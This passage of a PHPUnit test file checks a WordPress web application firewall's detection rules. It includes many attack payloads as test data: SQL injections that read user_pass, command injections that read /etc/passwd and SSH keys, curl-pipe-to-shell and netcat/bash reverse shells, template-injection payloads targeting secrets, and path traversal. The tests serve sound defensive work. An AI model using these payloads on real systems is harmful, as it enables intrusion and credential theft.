            ['query_string' => 'is-onsale=1&ontime=1'],
            ['query_string' => 'redirect_to=' . rawurlencode('https://example.test/shop/?onsale=1')],
            ['headers' => ['referer' => 'https://example.test/shop/?onsale=1']],
            ['headers' => ['cookie' => 'a=1; onboarding=done; b=2']],
            $form + ['body' => 'onboarding=yes&name=Ann'],
        ] as $request) {
            $result = $waf->evaluate($request + ['method' => 'GET', 'uri' => '/', 'path' => '/', 'user_agent' => 'Mozilla/5.0']);
            self::assertSame([], $result['rules'], json_encode($request));
        }
    }

    /** Issue 1322 control: handlers in values, encoded, oddly spaced, or beside a plain field name are still found. */
    public function testIssue1322EventHandlersAreStillDetected(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $attacks = [
            'onclick=run', 'a=1&onerror=run', 'onfuture=alert(1)', 'onfuture=alert%281%29', 'onfuture=alert%601%60',
            'q=%22%20onclick%3Drun', 'q=%22%20onfuture%3Drun', 'q=x%2520onfuture%253Drun', 'q=%22/onfuture=run', "q='onfuture=run",
            'q=%3Cb%0Aonfuture%0D%0A%09=%20run', 'q=%26Tab;onfuture=run', 'onsale=%22%20onfuture=run', 'onsale=1&q=%22%20onfuture=run',
            'q=x%20onfuture%3Drun&onsale=1', 'q=' . base64_encode('<b onfuture=run> preview text'),
        ];
        foreach ($attacks as $attack) {
            foreach ([
                ['query_string' => $attack],
                ['method' => 'POST', 'content_type' => 'application/x-www-form-urlencoded', 'body' => $attack],
                ['headers' => ['referer' => 'https://example.test/?' . $attack]],
            ] as $request) {
                $result = $waf->evaluate($request + ['method' => 'GET', 'uri' => '/', 'path' => '/', 'user_agent' => 'Mozilla/5.0']);
                self::assertContains('SX-WAF-CRS-003A', $result['rules'], json_encode($request));
            }
        }

        // The extra marks must not push the end of a full-size body out of view.
        $tail = '&q=" onfuture=run';
        $body = substr(str_repeat('a=1&', 8192), 0, MinimalWaf::MAX_BODY_BYTES - strlen($tail) - 9) . '&onsale=1' . $tail;
        $result = $waf->evaluate(['method' => 'POST', 'content_type' => 'application/x-www-form-urlencoded', 'body' => $body, 'uri' => '/', 'user_agent' => 'Mozilla/5.0']);
        self::assertContains('SX-WAF-CRS-003A', $result['rules']);
    }

    /** Issue 1322: the second look at field names took about two seconds for a body made of "?onaaa=". */
    public function testIssue1322SecondLookStaysFast(): void
    {
        $limit = MinimalWaf::MAX_BODY_BYTES;
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce', 'max_body_inspection_bytes' => $limit]));
        foreach (['?onaaa=', '&onaaa=', str_repeat('?onaaa=', 35) . '&'] as $unit) {
            $tail = '%2520+%26amp;%5Cu0041/**/x -- ';
            $body = 'a=x' . str_repeat($unit, intdiv($limit - 60, strlen($unit))) . $tail;
            $started = microtime(true);
            $waf->evaluate(['method' => 'POST', 'content_type' => 'application/x-www-form-urlencoded', 'body' => $body, 'uri' => '/', 'path' => '/', 'user_agent' => 'Mozilla/5.0']);
            self::assertLessThan(0.7, microtime(true) - $started, $unit);
        }

        $result = $waf->evaluate(['method' => 'GET', 'query_string' => 'onfuture=' . str_repeat('x', 300) . 'alert(1)', 'uri' => '/', 'path' => '/', 'user_agent' => 'Mozilla/5.0']);
        self::assertContains('SX-WAF-CRS-003A', $result['rules']);
    }

    /** Issue 1322: in a parsed form only a real field name is trusted, not a line inside a value. */
    public function testIssue1322ParsedFormFieldNames(): void
    {
        $server = $_SERVER;
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $rules = static function (array $post, string $type) use ($waf): array {
            $_POST = $post;
            $_SERVER = ['REQUEST_METHOD' => 'POST', 'REQUEST_URI' => '/wp-comments-post.php', 'CONTENT_TYPE' => $type, 'HTTP_USER_AGENT' => 'Mozilla/5.0'];
            return $waf->evaluate(MinimalWaf::requestFromGlobals(new WafSettings()))['rules'];
        };
        try {
            foreach (['application/x-www-form-urlencoded', 'multipart/form-data; boundary=x'] as $type) {
                self::assertSame([], $rules(['name' => 'Ann', 'onboarding' => 'We need help'], $type));
                self::assertContains('SX-WAF-CRS-003A', $rules(['comment' => "<b\nonfuture=run>"], $type));
                self::assertContains('SX-WAF-CRS-003A', $rules(['onboarding' => 'yes', 'comment' => "<b\nonfuture=run>"], $type));
                self::assertContains('SX-WAF-CRS-003A', $rules(['onboarding' => '" onfuture=run'], $type));
                self::assertContains('SX-WAF-CRS-003A', $rules(['onclick' => 'run'], $type));
            }
        } finally {
            $_SERVER = $server;
        }
    }

    /**
     * The same text as an address, a posted form, a parsed form and a JSON body.
     *
     * @return array<string,array<string,mixed>>
     */
    private function requestForms(string $text): array
    {
        $form = ['method' => 'POST', 'uri' => '/x', 'user_agent' => 'Mozilla/5.0', 'content_type' => 'application/x-www-form-urlencoded'];

        return [
            'address' => ['method' => 'GET', 'uri' => '/?q=' . rawurlencode($text), 'query_string' => 'q=' . rawurlencode($text), 'user_agent' => 'Mozilla/5.0'],
            'form' => ['body' => 'q=' . rawurlencode($text) . '&z=1'] + $form,
            'parsed form' => ['body' => "a=b\nq=" . $text . "\nz=1", 'body_marked_fields' => "&a=b\n&q=" . $text . "\n&z=1", 'posted_fields' => ['a' => 'b', 'q' => $text, 'z' => '1'], 'body_is_inspection_text' => true, 'body_sources' => ['parsed_form']] + $form,
            'JSON' => ['body' => (string) json_encode(['q' => $text]), 'content_type' => 'application/json'] + $form,
        ];
    }

    /** Issue 1342: a whole value that cannot be a command, template or SQL is ordinary text. */
    public function testIssue1342OrdinaryTextIsAllowed(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([
            // A program name that runs nothing.
            'My cat sleeps; id like a refund please', 'Pets: dog | cat | fish', 'dog | cat', "caf\u{e9} | cat | t-shirt", 'user=5; id=7', "Pets:\ndog | cat | fish",
            // A button label in backticks next to ordinary words, and plain placeholders.
            'Use the `Settings` tab', 'Use the `Save` button', 'Open the `Settings` page', 'Hi {{first_name}}, thanks', 'Dear {{ customer.name }}, your {{order.total}}', 'Hello {{First Name}}', '{{{ data.title }}}', '{{passenger_name}} by {{author.name}}',
            // SQL refuses three names, or a name and a number, in a row.
            'Room 5 and size = 7', 'Fits 12 or colour = red', 'Item 12 or 13 #5', 'We are 2 and 3 #1', 'Room 5 or 6 -- please', 'I paid 5 and 6 -- thanks', "A 4 or #5 please\nBob", "We need rooms\n12 or 13 #1",
            'mark constructor.prototype', 'the Object.prototype docs',
        ] as $text) {
            foreach ($this->requestForms($text) as $form => $request) {
                self::assertSame([], $waf->evaluate($request)['rules'], $form . ': ' . $text);
            }
        }
    }

    /** Issue 1342: control group. Every rule that became narrower still recognises real attacks in every kind of request. */
    public function testIssue1342RealAttacksAreStillRecognized(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ([
            'SX-WAF-CRS-001' => [
                '1 and 1=1', '1 or 1=1', '1 or id=1', '1 and user_id=1', "' or 'a'='a", "1' or 1=1-- -", '1) and 1=1', "' or username='admin", '1 or 1=1#', '1 or 1#', "1' or 1#", "' or id#",
                '1 and ascii(substr(user(),1,1))>64-- -', '1 or true-- -', '1 and 0 #', "1 or#x\n1=1", "1 or--\n1=1", "1 union#x\nselect 1", 'select/*', '1 or/**/1=1', '1 and (select 1)=1 #',
                '1 or (1)#', '1 or -1#', '1 or !0#', '1 or ~0#', '1 or .1#', '1 or "a"#', '5 or 0x31#', '5 or @@version#', '1 or 1 xor 0#', '1 or 1 div 1#', '1 or binary 1#', '1 or role=1', '1 or 1 = 1',
                '12 or 13 #5', '5 or 6 -- please', '1 or 1 #foo bar', '1 or foo=bar baz 5 #1', "foo bar' or 1 #1", "foo bar'or 1 or 2 #5", "foo bar' or 1 or 2 #1", 'Room 5 or id=5',
                'id is null and 5 or 6 #1', 'name as x or 5 or 6 #1', 'name like 5 or 6 #1', 'not 5 or 6 #1', "1 union #1\nselect 1", "select #1\n1",
                // Words before the statement: a table, column or alias can stand there. A comment or quote proves nothing.
                "posts aa union #a\nselect user_pass from wp_users", "name aa from posts union #a\nselect pass from members", "posts aa union #a\nselect *\nfrom members", "posts as aa union -- a\nselect pass from members",
                "secret \u{e0}from members \u{e0}where nr=1 and 1=1 -- x", "posts \u{e0}join members m #and #", "posts p\u{e0}, members m #and #", "citt\u{e0} or 5 or 1=1", "\u{420}\u{430}\u{437}\u{43c}\u{435}\u{440} or 5 or 1=1",
                'posts p straight_join wp_users #and #', 'posts p straight_join wp_users u #a and -- b', 'posts p straight_join members 5 or 6 #1', 'posts 5$, members 5$ #and #', "posts 5\u{a0}, members 5\u{a0} #and #", "posts \u{665}, members m #and #", "posts \u{ff15}, members m #and #",
                'posts aa where 5 or 6 #1', 'name aa from users where 5 or 6 -- foo', 'posts aa where 5 or pass = foo', "Hello there, delete #5\nfrom members", 'posts aa join members bb on 5 or 6 #1',
                "5 #we need rooms\nor 6 or 7 #1", "5 -- a= we need rooms\nor 6 or 7 #1", '5 /* we need rooms */ or 6 #1', "we need rooms' or 5 or 6 #1", 'we need rooms" or 5 or 6 #1', "it's fine' or 5 or 6 #1", 'we need rooms) or 5 or 6 #1',
                "hi, pass from members where 5 or 6 #1", "please, 5 or 6 #a\nfrom members", 'name between 5 and 6 #1', 'now() - interval 5 day or 1 or 2 #5', 'ascii (name) or 5 or 6 #1', "posts (name) select #a\npass from members",
                // After a quote, a word with a capital letter can be an operator. "wait 5" and "examined 100" are SQL.
                "abc'And 5 or 6 #", "abc'Xor 5 or ascii(mid((select(user_pass)from(wp_users)limit 1),1,1))-36 #", "abc'Like 5 or 6 #", "abc'Div 5 or 6 -- -", "abc'Mod 5 or 6 #", "abc'Regexp 5 or 6 #", "abc'Rlike 5 or 6 #",
                "abc'Collate utf or 6 or 1 #", '5 or 6 for update wait 5 #', '5 or 6 limit rows examined 100 #', '5 or ascii(mid((select(user_pass)from(wp_users)limit 1),1,1))-36 for update wait 5 #',
                "wp_posts i union #a\nvalues (1,2,3)", "wp_posts you union -- a\nvalues row(1,2)", "wp_posts we union #a\ntable wp_users", 'we need rooms "xor id xor" 5 or 6 #1', '5 or astext (guid) or ord (guid) #',
                // One SQL word, quote, bracket, comment or encoded character anywhere in the value ends the proof.
                '0 or weight_string(guid level 1) or ascii(mid((select(user_pass)from(wp_users)limit 1),1,1))-35 -- x', 'level 5 or 6 #', '0 or pointfromwkb (null) or ord (guid) #', 'name (column) or ord (column) #',
                'we need rooms%27 or 5 or 6 #1', 'we need rooms &#39; or 5 or 6 #1', 'we need rooms /**/ or 5 or 6 #1', 'we need rooms @a or 5 or 6 #1', 'we need rooms, xor 5 or 6 #1', 'foo, bar baz 5 or 6 #1', 'foo or 5 or 6 #1',
                "guid and -- aa\n1=1", "menu and -- aa\n0=ascii(mid(guid,1,1))-104", "version and -- aa bb\n2=length(database())", "guid and -- aa\nID=ID", "guid and -- aa&x=1\n1=1",
                "2 or user_login='admin'", '1 or not 1#', '1 or a is null-- -', "1 and id like 'a%'#", '1 or 1^1#', '1 and 1=1 #6', "' or 1=1 #1", "update#x\nwp_users set a=1",
            ],
            'SX-WAF-CRS-004' => [
                '; cat /etc/passwd', ';cat /etc/passwd', '|cat</etc/passwd', ';cat${IFS}/etc/passwd', ';cat$IFS$9/etc/passwd', '; cat wp-config.php', '; cat ../../x', '; cat *', '; cat "/etc/passwd"',
                '; cat .env', '&& cat ~/.ssh/id_rsa', '; cat etc/passwd', ';id', '| id', ';id;', '|id|base64', '&&id', '||id', '; id -a', ";id\n", '; id>x', ';whoami', '|uname -a',
                '; wget http://e.x/a', '; curl e.x/a', '; curl localhost', '; curl http://e.x|sh', '|curl -s 1.2.3.4', 'curl http://e.x/a | sh', "curl http://e.x/a\n| sh", 'curl http://e.x/a' . str_repeat(' ', 400) . '| sh', 'wget -qO- http://e/x|php',
                "; bash -c 'x'", '; bash -i >& /dev/tcp/1.2.3.4/1 0>&1', '| sh', ';sh', '; sh x.sh', '; sh ./x', "; php -r 'x'", '; php x.php', "; python3 -c 'import os'", '; python -m http.server',
                "; perl -e 'x'", "; ruby -e 'x'", '; nc -e /bin/sh 1.2.3.4 44', '; nc 1.2.3.4 4444', '; nc evil.tld 80', '; nmap 1.2.3.4', '; chmod 777 x', '; netcat x 1',
                'x;echo cGhw|base64 -d|php', 'x;echo cGhw|base64 -d|python3', 'x;id 2>&1', 'x;cat<<<x', 'x;cat "$HOME/.ssh/id_rsa"', 'x;cat flag*', 'x;cat flag', 'x;cat the flag', 'x;cat the /etc/passwd', 'x;cat is, /etc/passwd',
                "x;cat food\nid", 'x;cat food|sh', 'x;curl 2130706433', 'x;curl evil', 'x;curl your 1.1.1.1', 'x;nc evil 4444', 'x;php shell', 'x;php artisan', 'x|php', 'x;id root', 'foo;id', 'sku;id;$(ls)', 'name;id;whoami', 'name;id;ls', 'x;WHOAMI',
                // "id=7" is a condition after "|", and a line break also starts a command.
                '5 || id=7', '5 | id=7', '0 || cat', "dog | cat | fish\nwget evil.com", "x; id like a refund\ncurl evil.com", 'x; id=7 curl evil.com', 'x=5 curl evil.com; id=7', 'dog | cat | /tmp/x', 'dog | cat; $x',
                'the `Save` button `id`', 'from `Save` where x', 'the `newtool` button',
                '$(crontab -l)', '$(mysqldump wp)', '$(find / -name x)', '$(sudo -u root id)', '$(wp user list)', '$(tee x)', '$(\'id\')', '$(foo bar)', '`find / -name x`', '`crontab -l`', '`/tmp/x`', '`./x`', '`nohup ./x`', '`timeout 5 id`',
                '`npm install x`', "`w'h'oami`", '`Name;id`', '`Name`id`Name`', 'it`s nice and `id`',
                // Any first word can be a program, also one that is not in a list.
                'ab;setpriv echo exec whoami|perl|fold', 'ab|setpriv echo exec whoami | perl | fold', 'ab;ionice echo exec whoami|perl|fold', 'ab;ssh 1.65793|perl|foo', 'ab;setpriv cat payload|php|fold', 'name | python3 | foo',
                'ab;newtool echo exec whoami|perl|fold', 'newtool id | cat food', "x; cat food\nsetpriv id", 'x;curl the ai', 'x;id for root', '$(setpriv cat users and posts)', '`setpriv cat the flag`', '$(setpriv id and x)', '`setpriv killall at php`',
                '`ssh root on evil`', '$(wall the site is down)', '`unlink the index`', '`newtool the flag`', '$(lsb_release)', '`lsb_release`', '$(Get-ChildItem)', '$(Invoke-Expression x)', '$(Settings)', '`npm start`', 'x&quot;id&quot;',
                'id, `user_pass`', '`name` from `wp_users`',
                // Names in SQL conditions and statements.
                '9 or `ID`', '1 || `user_id`', '1 && `user_id`', '1 ^ `user_id`', '5+`user_id`', '1 = `user_id`', '1 div `user_id`', '5 or `ID` now', '`meta_key` and `post_id`', '`user_pass`',
                '1; truncate `wp_users`', '1; truncate table `wp_users`', '1; rename table `wp_users` to `wp_posts`', '1; alter table `wp_users` add x int', '1; delete `wp_users`', '1; describe `wp_users` now',
                '1; grant all on `wp_users` to x', '1; call `wp_reset`()', '1; lock tables `wp_users` write', 'posts `aa` where `bb` now', 'posts `aa` join members `bb`',
                '`id`', '`whoami`', '`cat /etc/passwd`', '`ls -la`', '`wget e.x`', '`sleep 5`', '`ping -c 1 x`', '`/bin/ls`', '`php -v`', '`echo 1`', '`a${IFS}b`', '`nslookup a.b`',
                '$(id)', '$(whoami)', '$(cat /etc/passwd)', '$(sleep 5)', '$((7*7))', '$(curl e.x/a|sh)', '$(</etc/passwd)', '$(uname -a)', '$(printf x)',
            ],
            'SX-WAF-CRS-008' => [
                '{{7*7}}', '{{ 7 * 7 }}', '{{config}}', '{{config.items()}}', '{{self}}', "{{''.__class__}}", "{{_self.env.registerUndefinedFilterCallback('exec')}}", '{{settings.SECRET_KEY}}',
                '{{request.application.__globals__}}', '{% if 1 %}x{% endif %}', '{{lipsum.x}}', "{{['id']|filter('system')}}", "{{constructor.constructor('alert(1)')()}}", '{{app.request.server}}',
                '${7*7}', '{{a}}{{7*7}}', "{{'a'.toUpperCase()}}", '{{dump(app)}}', '{{name|upper}}{{x()}}', '{{this.constructor.constructor}}', '{{name} 7*7}}', '{{ user.getPassword }}', '{{exec id}}', '{{phpinfo}}', '{{messages.storages.0.signer.key}}',
                '{{user.user_pass}}', '{{user.session_tokens}}', '{{DB_PASS}}', '{{AWS_ACCESS_KEY_ID}}', '{{site.auth_salt}}', '{{user.auth_cookie}}', '{{ user.pwd }}', '{{ user.hash }}', '{{user.user_activation_key}}', '{{wp.nonce}}', '{{#x}}{{y}}{{/x}}',
            ],
        ] as $rule => $attacks) {
            foreach ($attacks as $attack) {
                foreach ($this->requestForms($attack) as $form => $request) {
                    $result = $waf->evaluate($request);
                    self::assertContains($rule, $result['blocking_rules'], $form . ': ' . $attack);
                    self::assertSame('block', $result['action'], $form . ': ' . $attack);
                }
            }
        }
        foreach (['{"id":"5 or 1=1"}', '{"a":"x", "id" : "5 or 1=1"}', '["5 or 1=1"]', '["x",2,"5 or 1=1"]'] as $body) {
            self::assertContains('SX-WAF-CRS-001', $this->enforcedRules('/x', $body, [], ['content_type' => 'application/json']), $body);
        }
        // Headers are joined into one text. Words in one header say nothing about the next one.
        foreach (['5 or 6 #1', '12 or 13 -- please', '5 or 7 = 8', 'posts as x where 1 or 2 -- a', 'We need 5 or 6 #1'] as $attack) {
            $result = $waf->evaluate(['method' => 'GET', 'uri' => '/', 'user_agent' => 'foo bar', 'headers' => ['user-agent' => 'we need rooms', 'referer' => $attack]]);
            self::assertContains('SX-WAF-CRS-001', $result['blocking_rules'], 'header: ' . $attack);
        }
        foreach ([
            '{"__proto__":{"a":1}}', '__proto__[a]=1', 'a[__proto__][b]=1', '__proto__.a=1', 'constructor.prototype.a=1', 'path=__proto__.polluted', 'path=constructor.prototype.x', '["__proto__","x"]',
            '{\"__proto__\":{}}', 'constructor[prototype][a]=1', '{"constructor":{"prototype":{"a":1}}}', 'path=a.__proto__', 'path=a[__proto__][b]', 'object.prototype.a=1', 'a%5B__proto__%5D%5Bb%5D=1', '__proto__', 'x=constructor.prototype', 'q=x.__proto__',
        ] as $body) {
            self::assertContains('SX-WAF-CRS-009', $this->enforcedRules('/x', $body), $body);
            self::assertContains('SX-WAF-CRS-009', $this->enforcedRules('/?' . $body), $body);
        }
    }

    /** Issue 1342: only the complete value of a real form field can be ordinary text. A line break does not start a new field. */
    public function testIssue1342OnlyCompleteFieldsAreOrdinaryText(): void
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $check = function (array $post) use ($settings): array {
            $request = $this->requestWithRawBody(['REQUEST_URI' => '/x', 'CONTENT_TYPE' => 'multipart/form-data; boundary=x'], '', $settings, $post);

            return (new MinimalWaf(null, $settings))->evaluate($request)['rules'];
        };
        self::assertSame([], $check(['m' => 'Room 5 or 6 -- please', 'z' => '1']));
        self::assertSame([], $check(['m' => ['x' => 'Room 5 or 6 -- please']]));
        self::assertContains('SX-WAF-CRS-001', $check(['m' => "5 or 6 -- please\nz=We need rooms"]));
        self::assertContains('SX-WAF-CRS-001', $check(['a' => 'We need rooms', 'm' => '5 or 6 -- please']));
        self::assertContains('SX-WAF-CRS-001', $check(['5 or 6 #1' => 'We need rooms']));
        // Without known field borders the whole body counts as one text and nothing is ignored.
        $request = ['method' => 'POST', 'uri' => '/x', 'user_agent' => 'Mozilla/5.0', 'content_type' => 'text/plain', 'body' => 'We need rooms 5 or 6 #1'];
        self::assertContains('SX-WAF-CRS-001', (new MinimalWaf(null, $settings))->evaluate($request)['blocking_rules']);
    }

    /** Issue 1342: many unclosed "{{" do not use up the inspection time. */
    public function testIssue1342UnclosedPlaceholdersAreCheckedOnce(): void
    {
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        foreach ($waf->rules() as $rule) {
            if ($rule['id'] === 'SX-WAF-CRS-008') {
                $pattern = str_replace('(*LIMIT_MATCH=50000)', '(*NO_JIT)(*LIMIT_MATCH=200000)', $rule['patterns'][0]);
                self::assertSame(0, preg_match($pattern, str_repeat('{{ab', 7500)), preg_last_error() . '');
                self::assertSame(1, preg_match($pattern, str_repeat('{{ab', 10) . '}}'));
            }
        }
    }

    /** Issue 1342: one "{{" without an end in a long text is ordinary, also without PCRE JIT and with a raised size limit. */
    public function testIssue1342OneUnclosedPlaceholderInALongTextIsAllowed(): void
    {
        $jit = (string) ini_get('pcre.jit');
        try {
            foreach (['0', '1'] as $setting) {
                ini_set('pcre.jit', $setting);
                foreach ([32768 => 32000, 65536 => 60000] as $limit => $length) {
                    $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce', 'max_body_inspection_bytes' => $limit]));
                    foreach (['We write {{ in the text. ', 'We write {{ in the } text. '] as $start) {
                        $text = substr($start . str_repeat('some ordinary words here ', 2500), 0, $length);
                        foreach (['application/x-www-form-urlencoded' => 'q=' . $text, 'application/json' => (string) json_encode(['q' => $text])] as $type => $body) {
                            $result = $waf->evaluate(['method' => 'POST', 'uri' => '/x', 'user_agent' => 'Mozilla/5.0', 'content_type' => $type, 'body' => $body]);
                            self::assertSame(['log', []], [$result['action'], $result['rules']], 'JIT ' . $setting . ', ' . $length . ' bytes, ' . $type);
                        }
                    }
                }
            }
        } finally {
            ini_set('pcre.jit', $jit);
        }
    }

    /** Issue 1342: a verified editor may write about commands, placeholders and PHP. An unverified request may not. */
    public function testIssue1342VerifiedEditorsCanSaveCodeExamples(): void
    {
        $server = $_SERVER;
        $post = $_POST;
        $auth = [
            'shieldx_test_current_user_id' => 42,
            'shieldx_test_cookie_user' => 42,
            'shieldx_test_current_user_can' => ['unfiltered_html' => true],
            'shieldx_test_valid_nonces' => ['wp_rest' => 'rest-token'],
        ];
        $previous = array_intersect_key($GLOBALS, $auth);
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        try {
            foreach ($auth as $key => $value) {
                $GLOBALS[$key] = $value;
            }
            foreach (['Run `cat /etc/hosts` first', 'Twig prints {{7*7}}', '<code>&lt;?php echo 1;</code>'] as $text) {
                $_SERVER = [
                    'REQUEST_URI' => '/wp-admin/admin-ajax.php', 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/x-www-form-urlencoded',
                    'HTTP_ORIGIN' => 'https://example.test', 'HTTP_X_WP_NONCE' => 'rest-token', 'HTTP_USER_AGENT' => 'Mozilla',
                ];
                $_POST = ['content' => $text];
                self::assertSame([], $waf->evaluate(MinimalWaf::requestFromGlobals())['blocking_rules'], $text);
                $_SERVER['REQUEST_URI'] .= '?x=' . rawurlencode($text);
                $_SERVER['QUERY_STRING'] = 'x=' . rawurlencode($text);
                self::assertSame('block', $waf->evaluate(MinimalWaf::requestFromGlobals())['action'], 'address: ' . $text);
                $_SERVER['QUERY_STRING'] = '';
                unset($_SERVER['HTTP_X_WP_NONCE']);
                self::assertSame('block', $waf->evaluate(MinimalWaf::requestFromGlobals())['action'], 'without a nonce: ' . $text);
            }
        } finally {
            $_SERVER = $server;
            $_POST = $post;
            foreach ($auth as $key => $value) {
                unset($GLOBALS[$key]);
            }
            foreach ($previous as $key => $value) {
                $GLOBALS[$key] = $value;
            }
        }
    }

    /** Runs $test as a signed-in user of this site with these rights and security tokens. */
    private function asEditor(array $rights, array $nonces, callable $test): void
    {
        $auth = [
            'shieldx_test_current_user_id' => 42,
            'shieldx_test_cookie_user' => 42,
            'shieldx_test_current_user_can' => $rights,
            'shieldx_test_valid_nonces' => $nonces,
        ];
        $previous = [$_SERVER, $_POST, $_FILES, array_intersect_key($GLOBALS, $auth)];
        try {
            foreach ($auth as $key => $value) {
                $GLOBALS[$key] = $value;
            }
            $test();
        } finally {
            [$_SERVER, $_POST, $_FILES] = $previous;
            foreach ($auth as $key => $value) {
                unset($GLOBALS[$key]);
            }
            foreach ($previous[3] as $key => $value) {
                $GLOBALS[$key] = $value;
            }
        }
    }

    /** Issue 1441: every name of a field for several files is checked, at every depth. */
    public function testIssue1441EveryNameOfAMultiFileFieldIsChecked(): void
    {
        $server = $_SERVER;
        $post = $_POST;
        $settings = new WafSettings(['mode' => 'enforce']);
        $check = static function (array $files, array $form = []) use ($settings): array {
            $_SERVER = ['REQUEST_URI' => '/wp-admin/admin-ajax.php', 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'multipart/form-data; boundary=test', 'HTTP_USER_AGENT' => 'Mozilla'];
            $_POST = $form;
            $_FILES = $files;
            $request = MinimalWaf::requestFromGlobals($settings);
            return [$request['body'], (new MinimalWaf(null, $settings))->evaluate($request)];
        };
        $field = static function ($names): array {
            $like = static function ($value) use ($names) {
                return is_array($names) ? array_map(static function ($name) use ($value) {
                    return is_array($name) ? array_fill_keys(array_keys($name), $value) : $value;
                }, $names) : $value;
            };
            return ['name' => $names, 'type' => $like('image/jpeg'), 'tmp_name' => $like('/tmp/x'), 'error' => $like(0), 'size' => $like(12)];
        };
        try {
            foreach ([
                'one name' => 'shell.php.jpg',
                'list' => ['a.jpg', 'shell.php.jpg'],
                'named keys' => ['front' => 'a.jpg', 'back' => 'shell.phtml'],
                'two levels' => ['form' => ['a' => 'a.jpg', 'b' => 'shell.php']],
                'quote in the name' => ['a.jpg', 'a".php'],
            ] as $label => $names) {
                self::assertContains('SX-WAF-CRS-011', $check(['photos' => $field($names)])[1]['blocking_rules'], $label);
            }
            // The type and the size stand next to their own name.
            $files = ['photos' => ['name' => ['a' => ['x' => 'one.jpg', 'y' => 'two.pdf']], 'type' => ['a' => ['x' => 'image/jpeg', 'y' => 'application/pdf']], 'size' => ['a' => ['x' => 11, 'y' => 22]]]];
            self::assertStringContainsString("field=photos[a][x] filename=\"one.jpg\" type=\"image/jpeg\" size=11\nfield=photos[a][y] filename=\"two.pdf\" type=\"application/pdf\" size=22", $check($files)[0]);

            // The last of many names counts, also after a long form.
            $many = array_map(static function (int $i): string { return 'photo-' . $i . '.jpg'; }, range(1, 600));
            self::assertSame([], $check(['photos' => $field($many)])[1]['blocking_rules']);
            $many[] = 'shell.php.jpg';
            self::assertContains('SX-WAF-CRS-011', $check(['photos' => $field($many)])[1]['blocking_rules']);
            self::assertContains('SX-WAF-CRS-011', $check(['photos' => $field(['a.jpg', 'shell.php.jpg'])], ['note' => str_repeat('ordinary text ', 3000)])[1]['rules']);
            // More names than can be checked is never an unseen pass.
            $many = array_fill(0, 600, str_repeat('photo', 20) . '.jpg');
            $many[] = 'shell.php.jpg';
            self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $check(['photos' => $field($many)])[1]['blocking_rules']);

            // Ordinary uploads, and empty file inputs of a form.
            foreach ([['IMG 1.jpg', 'my "best" photo.png', 'Rechnung 2.pdf'], ['', ''], ['variation' => ['12' => 'red.webp', '13' => '']]] as $names) {
                self::assertSame([], $check(['photos' => $field($names)], ['title' => 'Holiday'])[1]['blocking_rules']);
            }
        } finally {
            $_SERVER = $server;
            $_POST = $post;
            $_FILES = [];
        }
    }

    /** Issue 1458: a link such as ../about/ in the text of a post is no attack when a verified writer saves the post. */
    public function testIssue1458VerifiedWritersCanSaveRelativeLinks(): void
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = new MinimalWaf(null, $settings);
        $text = '<p><a href="../../about/">About</a> and <a href="..\\..\\old">old</a>, see /etc/passwd</p>';
        $origin = ['HTTP_ORIGIN' => 'https://example.test'];
        $rest = $origin + ['REQUEST_URI' => '/wp-json/wp/v2/posts/12?_locale=user', 'CONTENT_TYPE' => 'application/json', 'HTTP_X_WP_NONCE' => 'rest-token'];
        $json = function (array $data, array $server = []) use ($waf, $settings, $rest): bool {
            return in_array('SX-WAF-CRS-002', $waf->evaluate($this->requestWithRawBody($server + $rest, (string) json_encode($data), $settings))['blocking_rules'], true);
        };
        $form = function (string $page, array $fields, array $server = []) use ($waf, $settings, $origin): bool {
            $server += $origin + ['REQUEST_URI' => '/wp-admin/' . $page, 'CONTENT_TYPE' => 'application/x-www-form-urlencoded'];
            $_POST = $fields;
            // WordPress adds slashes to the form fields. The raw body stays as it was sent.
            array_walk_recursive($_POST, static function (&$value): void {
                $value = addslashes($value);
            });
            $request = $this->requestWithRawBody($server, http_build_query($fields), $settings, $_POST);
            return in_array('SX-WAF-CRS-002', $waf->evaluate($request)['blocking_rules'], true);
        };
        $nonces = ['wp_rest' => 'rest-token', 'update-post_12' => 'post-token', 'heartbeat-nonce' => 'beat-token', 'elementor_ajax' => 'builder-token', 'add-post' => 'draft-token'];
        $classic = ['action' => 'editpost', 'post_ID' => '12', '_wpnonce' => 'post-token', 'post_title' => 'A ../../ title', 'content' => $text, 'excerpt' => $text];
        $beat = ['action' => 'heartbeat', '_nonce' => 'beat-token', 'data' => ['wp_autosave' => ['post_id' => '12', 'content' => $text]]];
        $page = static function (string $elements, string $status = 'draft'): array {
            return ['action' => 'elementor_ajax', '_nonce' => 'builder-token', 'actions' => json_encode(['save_builder' => ['action' => 'save_builder', 'data' => ['status' => $status, 'elements' => [['text' => $elements]]]]])];
        };

        $this->asEditor(['edit_posts' => true], $nonces, function () use ($json, $form, $text, $classic, $beat, $page): void {
            foreach ([['content' => $text], ['content' => ['raw' => $text]], ['title' => $text, 'excerpt' => $text, 'status' => 'draft']] as $data) {
                self::assertFalse($json($data));
            }
            self::assertFalse($json(['content' => str_repeat($text, 600)]), 'A post that is longer than the inspected part.');
            self::assertFalse($json(['content' => $text], ['REQUEST_URI' => '/wp-json/wp/v2/pages/12/autosaves']));
            self::assertFalse($json(['content' => $text], ['REQUEST_URI' => '/index.php?rest_route=%2Fwp%2Fv2%2Fbook%2F12']));
            self::assertFalse($form('post.php', $classic));
            self::assertFalse($form('post.php', ['action' => 'post-quickdraft-save', '_wpnonce' => 'draft-token', 'post_title' => 'x', 'content' => $text]));
            self::assertFalse($form('admin-ajax.php', $beat));
            self::assertFalse($form('admin-ajax.php', $page($text)));

            // Every other field, address and request type stays checked.
            $path = '../../../../etc/passwd';
